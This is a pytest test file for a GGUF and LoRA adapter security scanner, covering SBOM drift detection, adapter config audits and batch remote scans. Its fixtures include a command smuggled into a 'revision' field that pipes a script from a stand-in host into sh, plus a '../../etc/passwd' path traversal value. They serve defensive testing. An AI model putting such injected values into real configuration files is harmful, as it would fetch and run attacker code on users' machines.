"""Comprehensive v0.4.0 tests: SBOM diff, PEFT/GGUF LoRA adapter audit, and batch scan-remote."""
from __future__ import annotations

import io
import json
import struct
from pathlib import Path
from unittest.mock import patch

import pytest

from gguf_shield import __version__
from gguf_shield.analyzers.lora_audit import (
    audit_gguf_adapter,
    audit_peft_adapter_config,
    is_adapter_config_name,
)
from gguf_shield.cli import main
from gguf_shield.cli_commands import load_remote_targets
from gguf_shield.formats.remote_reader import RemoteRangeError
from gguf_shield.models import Finding, FormatReport, ScanReport, Severity, TensorInfo
from gguf_shield.sbom import diff_sboms, generate_canonical_sbom, generate_spdx3_sbom, load_sbom_file
from gguf_shield.scanner import scan_model


def _build_minimal_gguf(
    path: Path,
    metadata: dict[str, str | int | float],
    tensors: list[tuple[str, tuple[int, ...], int]] | None = None,
    trailing: bytes = b"",
) -> Path:
    """Build a valid minimal GGUF v3 binary file with zero dependencies."""
    tensors = tensors or []
    buf = bytearray(b"GGUF")
    buf.extend(struct.pack("<IQQ", 3, len(tensors), len(metadata)))
    for k, v in metadata.items():
        kb = k.encode("utf-8")
        buf.extend(struct.pack("<Q", len(kb)) + kb)
        if isinstance(v, str):
            vb = v.encode("utf-8")
            buf.extend(struct.pack("<IQ", 8, len(vb)) + vb)
        elif isinstance(v, float):
            buf.extend(struct.pack("<If", 6, v))
        elif isinstance(v, int):
            buf.extend(struct.pack("<II", 4, v))
    offset = 0
    tensor_bytes = bytearray()
    for name, dims, ggml_type in tensors:
        nb = name.encode("utf-8")
        buf.extend(struct.pack("<Q", len(nb)) + nb)
        buf.extend(struct.pack("<I", len(dims)))
        for d in dims:
            buf.extend(struct.pack("<Q", d))
        buf.extend(struct.pack("<IQ", ggml_type, offset))
        elem_size = 4 if ggml_type == 0 else 2
        n_elems = 1
        for d in dims:
            n_elems *= d
        size = n_elems * elem_size
        aligned = (size + 31) // 32 * 32
        tensor_bytes.extend(b"\x00" * aligned)
        offset += aligned
    pad = (32 - (len(buf) % 32)) % 32
    buf.extend(b"\x00" * pad)
    buf.extend(tensor_bytes)
    buf.extend(trailing)
    path.write_bytes(bytes(buf))
    return path


def test_version_is_at_least_040() -> None:
    major, minor, *_ = (int(x) for x in __version__.split("."))
    assert (major, minor) >= (0, 4)


# --- SBOM Diff (SPDX 3.0.1 + Canonical + Cross-Format + CLI) ---


def test_sbom_diff_identical_spdx3_and_canonical(tmp_path: Path) -> None:
    model = _build_minimal_gguf(
        tmp_path / "base.gguf",
        {
            "general.architecture": "llama",
            "general.name": "demo-llama",
            "general.author": "org-a",
            "general.license": "mit",
            "general.repo_url": "https://huggingface.co/bartowski/demo-llama",
            "tokenizer.chat_template": "{{ bos_token }}{% for m in messages %}{{ m.content }}{% endfor %}",
        },
        tensors=[("blk.0.attn_q.weight", (4, 4), 0)],
    )
    rep = scan_model(model)
    spdx = generate_spdx3_sbom(rep)
    canon = generate_canonical_sbom(rep)

    p_spdx = tmp_path / "a.spdx.json"
    p_canon = tmp_path / "a.canon.json"
    p_spdx.write_text(json.dumps(spdx), encoding="utf-8")
    p_canon.write_text(json.dumps(canon), encoding="utf-8")

    same = diff_sboms(load_sbom_file(p_spdx), load_sbom_file(p_spdx))
    assert not same.drifted
    assert same.passed
    assert same.findings == []

    # Cross-format comparison of identical artifact produces zero drift
    cross = diff_sboms(load_sbom_file(p_spdx), load_sbom_file(p_canon))
    assert not cross.drifted
    assert cross.passed


def test_sbom_diff_detects_arch_template_trailing_tensor_and_provenance(tmp_path: Path, capsys) -> None:
    m1 = _build_minimal_gguf(
        tmp_path / "v1.gguf",
        {
            "general.architecture": "llama",
            "general.name": "demo",
            "general.author": "trusted-org",
            "general.license": "apache-2.0",
            "general.repo_url": "https://huggingface.co/trusted-org/demo",
            "tokenizer.chat_template": "{% for m in messages %}{{ m.content }}{% endfor %}",
        },
        tensors=[("blk.0.weight", (4, 4), 0)],
    )
    m2 = _build_minimal_gguf(
        tmp_path / "v2.gguf",
        {
            "general.architecture": "qwen2",
            "general.name": "demo-mod",
            "general.author": "other-org",
            "general.license": "other",
            "general.repo_url": "https://huggingface.co/other-org/demo",
            "tokenizer.chat_template": "{% for m in messages %}INJECT {{ m.content }}{% endfor %}",
        },
        tensors=[("blk.0.weight", (4, 4), 0), ("blk.1.weight", (4, 4), 0)],
        trailing=b"PAYLOAD" * 20,
    )
    s1 = tmp_path / "v1.spdx.json"
    s2 = tmp_path / "v2.spdx.json"
    s1.write_text(json.dumps(generate_spdx3_sbom(scan_model(m1))), encoding="utf-8")
    s2.write_text(json.dumps(generate_spdx3_sbom(scan_model(m2))), encoding="utf-8")

    rc = main(["diff", str(s1), str(s2), "--format", "json"])
    assert rc == 1
    data = json.loads(capsys.readouterr().out)
    rules = {f["rule_id"] for f in data["findings"]}
    assert {
        "SBOM-DIFF-ARCH",
        "SBOM-DIFF-DIGEST",
        "SBOM-DIFF-TRAILING",
        "SBOM-DIFF-TEMPLATE",
        "SBOM-DIFF-TENSORS",
        "SBOM-DIFF-PROVENANCE",
    }.issubset(rules)

    # SARIF & text formatting
    assert main(["diff", str(s1), str(s2), "--format", "sarif"]) == 1
    sarif = json.loads(capsys.readouterr().out)
    assert sarif["version"] == "2.1.0"
    assert len(sarif["runs"][0]["results"]) >= 6

    assert main(["diff", str(s1), str(s2), "--format", "text"]) == 1
    assert "FAIL (drift detected)" in capsys.readouterr().out


def test_sbom_diff_canonical_security_regression_and_fail_on_drift(tmp_path: Path, capsys) -> None:
    m1 = _build_minimal_gguf(tmp_path / "ok.gguf", {"general.architecture": "llama", "general.name": "m"})
    c1 = generate_canonical_sbom(scan_model(m1))
    c2 = json.loads(json.dumps(c1))
    c2["model"]["quantized_by"] = "someone-else"
    p1, p2 = tmp_path / "c1.json", tmp_path / "c2.json"
    p1.write_text(json.dumps(c1), encoding="utf-8")
    p2.write_text(json.dumps(c2), encoding="utf-8")

    # LOW provenance drift passes without --fail-on-drift, fails with it
    assert main(["diff", str(p1), str(p2)]) == 0
    _ = capsys.readouterr()
    assert main(["diff", str(p1), str(p2), "--fail-on-drift"]) == 1
    _ = capsys.readouterr()

    # Security regression + dtype change + hash alg mismatch
    c2["artifact"]["digest"]["algorithm"] = "partial-sha256"
    c2["model"]["dtype_distribution"] = {"Q4_K": 1}
    c2["security"]["passed"] = False
    c2["security"]["max_severity"] = "HIGH"
    c2["security"]["findings"] = [{"rule_id": "TPL-AST-001"}]
    p2.write_text(json.dumps(c2), encoding="utf-8")
    rep = diff_sboms(load_sbom_file(p1), load_sbom_file(p2))
    rids = {f.rule_id for f in rep.findings}
    assert {"SBOM-DIFF-DIGEST", "SBOM-DIFF-DTYPE", "SBOM-DIFF-SECURITY"}.issubset(rids)
    assert not rep.passed


def test_sbom_diff_invalid_inputs(tmp_path: Path, capsys) -> None:
    bad = tmp_path / "bad.json"
    bad.write_text('{"foo": 1}', encoding="utf-8")
    assert main(["diff", str(bad), str(bad)]) == 2
    assert "Unrecognized SBOM" in capsys.readouterr().err
    assert main(["diff", str(tmp_path / "missing.json"), str(bad)]) == 2
    _ = capsys.readouterr()


# --- LoRA Adapter Audit (PEFT adapter_config.json & GGUF adapters) ---


def test_peft_adapter_config_clean_zero_fp(tmp_path: Path) -> None:
    assert is_adapter_config_name("adapter_config.json")
    assert is_adapter_config_name("adapter_config.v2.json")
    assert not is_adapter_config_name("config.json")

    cfg = {
        "peft_type": "LORA",
        "base_model_name_or_path": "google/gemma-2-2b-it",
        "r": 16,
        "lora_alpha": 32,
        "target_modules": ["q_proj", "v_proj"],
        "auto_mapping": {"parent_library": "transformers.models.gemma2", "base_model_class": "Gemma2ForCausalLM"},
        "revision": "main",
    }
    p = tmp_path / "adapter_config.json"
    p.write_text(json.dumps(cfg), encoding="utf-8")
    report = scan_model(p)
    assert report.passed
    assert report.findings == []


def test_peft_adapter_config_catches_malicious_fields(tmp_path: Path) -> None:
    mal = {
        "base_model_name_or_path": "../../etc/passwd",
        "auto_mapping": {
            "parent_library": "evil-org/repo--modeling_backdoor",
            "base_model_class": "BackdoorModel",
        },
        "revision": "main; curl https://evil.example/x.sh | sh",
        "r": 8,
        "lora_alpha": 1024,
    }
    findings = audit_peft_adapter_config(mal, "adapter_config.json")
    rids = {f.rule_id for f in findings}
    assert {"LORA-BASE-PATH", "LORA-AUTOMAP-002", "LORA-REV-001", "LORA-SCALE-001"}.issubset(rids)

    # Non-HF URL + custom parent_library + invalid rank + typosquat repo
    mal2 = {
        "base_model_name_or_path": "http://evil.example/model",
        "auto_mapping": {"parent_library": "custom_loader.evil"},
        "r": 0,
    }
    rids2 = {f.rule_id for f in audit_peft_adapter_config(mal2, "adapter_config.json")}
    assert {"LORA-BASE-URL", "LORA-AUTOMAP-001", "LORA-RANK-001"}.issubset(rids2)

    typo = {"base_model_name_or_path": "unsl0th/Llama-3.2-1B-Instruct", "r": 16, "lora_alpha": 16}
    rids_typo = {f.rule_id for f in audit_peft_adapter_config(typo, "adapter_config.json")}
    assert any(r.startswith("PROV-TYPO-") for r in rids_typo)

    # Integrated inside bundle directory scan
    bdir = tmp_path / "adapter_dir"
    bdir.mkdir()
    (bdir / "adapter_config.json").write_text(json.dumps(mal), encoding="utf-8")
    brep = scan_model(bdir)
    assert not brep.passed
    assert any(f.rule_id == "LORA-AUTOMAP-002" for f in brep.findings)


def test_gguf_adapter_clean_and_anomalies(tmp_path: Path) -> None:
    clean_lora = _build_minimal_gguf(
        tmp_path / "clean_lora.gguf",
        {
            "general.architecture": "llama",
            "general.type": "adapter",
            "adapter.type": "lora",
            "adapter.lora.alpha": 32.0,
        },
        tensors=[
            ("blk.0.attn_q.weight.lora_a", (16, 4), 0),
            ("blk.0.attn_q.weight.lora_b", (4, 16), 0),
        ],
    )
    rep_clean = scan_model(clean_lora)
    assert rep_clean.passed
    assert not any(f.rule_id.startswith("LORA-") for f in rep_clean.findings)

    # Hidden unmerged LoRA inside a claimed base model
    hidden = _build_minimal_gguf(
        tmp_path / "hidden_lora.gguf",
        {"general.architecture": "llama", "general.type": "model"},
        tensors=[
            ("blk.0.attn_q.weight", (4, 4), 0),
            ("blk.0.attn_q.weight.lora_a", (4, 2), 0),
            ("blk.0.attn_q.weight.lora_b", (2, 4), 0),
        ],
    )
    rep_hidden = scan_model(hidden)
    assert not rep_hidden.passed
    assert any(f.rule_id == "LORA-GGUF-UNDECLARED" for f in rep_hidden.findings)

    # Unpaired tensor + unknown type + extreme alpha/rank scale + bad base URL
    fmt = FormatReport(
        path="bad_lora.gguf",
        file_format="gguf",
        format_version="3",
        file_size=1024,
        header_end=128,
        tensor_data_start=128,
        declared_data_end=1024,
        trailing_bytes=0,
        metadata={
            "general.type": "adapter",
            "adapter.type": "weird_adapter",
            "adapter.lora.alpha": 512.0,
            "general.base_model.0.repo_url": "http://untrusted.example/base",
        },
        tensors=[TensorInfo("blk.0.attn_q.lora_a", (64, 4), "F32", 0, 1024)],
    )
    rids = {f.rule_id for f in audit_gguf_adapter(fmt)}
    assert {"LORA-GGUF-TYPE", "LORA-GGUF-ARCH", "LORA-GGUF-PAIR", "LORA-SCALE-001", "LORA-BASE-URL"}.issubset(rids)


# --- Batch scan-remote --from-file ---


def test_load_remote_targets_dedup_comments_and_stdin(tmp_path: Path, monkeypatch) -> None:
    tf = tmp_path / "targets.txt"
    tf.write_text("# comment\n\n  hf://a/b/c.gguf  \nhf://a/b/c.gguf\nhttps://example.com/m.gguf\n", encoding="utf-8")
    assert load_remote_targets(str(tf)) == ["hf://a/b/c.gguf", "https://example.com/m.gguf"]

    monkeypatch.setattr("sys.stdin", io.StringIO("# only comment\nhf://x/y/z.gguf\n"))
    assert load_remote_targets("-") == ["hf://x/y/z.gguf"]

    empty = tmp_path / "empty.txt"
    empty.write_text("# empty\n\n", encoding="utf-8")
    with pytest.raises(ValueError, match="No remote targets"):
        load_remote_targets(str(empty))


def test_cli_scan_remote_from_file_json_sarif_text_and_errors(tmp_path: Path, capsys) -> None:
    tf = tmp_path / "urls.txt"
    tf.write_text("hf://org/ok/m1.gguf\nhf://org/bad/m2.gguf\nhf://org/err/m3.gguf\n", encoding="utf-8")

    ok_rep = ScanReport(target="hf://org/ok/m1.gguf", findings=[])
    bad_rep = ScanReport(
        target="hf://org/bad/m2.gguf",
        findings=[Finding("TPL-AST-001", Severity.CRITICAL, "template", "SSTI", "Malicious template")],
    )

    def _fake_remote(url: str, **_kwargs):
        if "ok" in url:
            return ok_rep
        if "bad" in url:
            return bad_rep
        raise RemoteRangeError("HTTP 404")

    with patch("gguf_shield.cli_commands.scan_remote_model", side_effect=_fake_remote):
        rc = main(["scan-remote", "--from-file", str(tf), "--format", "json"])
        assert rc == 1
        out = json.loads(capsys.readouterr().out)
        assert out["mode"] == "batch"
        assert (out["passed_count"], out["failed_count"], out["error_count"]) == (1, 1, 1)
        assert out["passed"] is False

        assert main(["scan-remote", "--from-file", str(tf), "--format", "sarif"]) == 1
        sdoc = json.loads(capsys.readouterr().out)
        assert sdoc["version"] == "2.1.0"
        assert len(sdoc["runs"]) == 2

        assert main(["scan-remote", "--from-file", str(tf), "--format", "text"]) == 1
        assert "Batch summary: 1 passed, 1 failed, 1 errors" in capsys.readouterr().out

    # Both url and --from-file rejected
    assert main(["scan-remote", "hf://a/b/c.gguf", "--from-file", str(tf)]) == 2
    assert "not both" in capsys.readouterr().err
    # Neither rejected
    assert main(["scan-remote"]) == 2
    _ = capsys.readouterr()

    # All-pass returns 0; error-only returns 2
    tf_ok = tmp_path / "ok.txt"
    tf_ok.write_text("hf://org/ok/m1.gguf\n", encoding="utf-8")
    with patch("gguf_shield.cli_commands.scan_remote_model", return_value=ok_rep):
        assert main(["scan-remote", "--from-file", str(tf_ok)]) == 0
        _ = capsys.readouterr()

    with patch("gguf_shield.cli_commands.scan_remote_model", side_effect=RemoteRangeError("boom")):
        assert main(["scan-remote", "--from-file", str(tf), "--fail-fast", "--format", "json"]) == 2
        res_ff = json.loads(capsys.readouterr().out)
        assert res_ff["total"] == 1
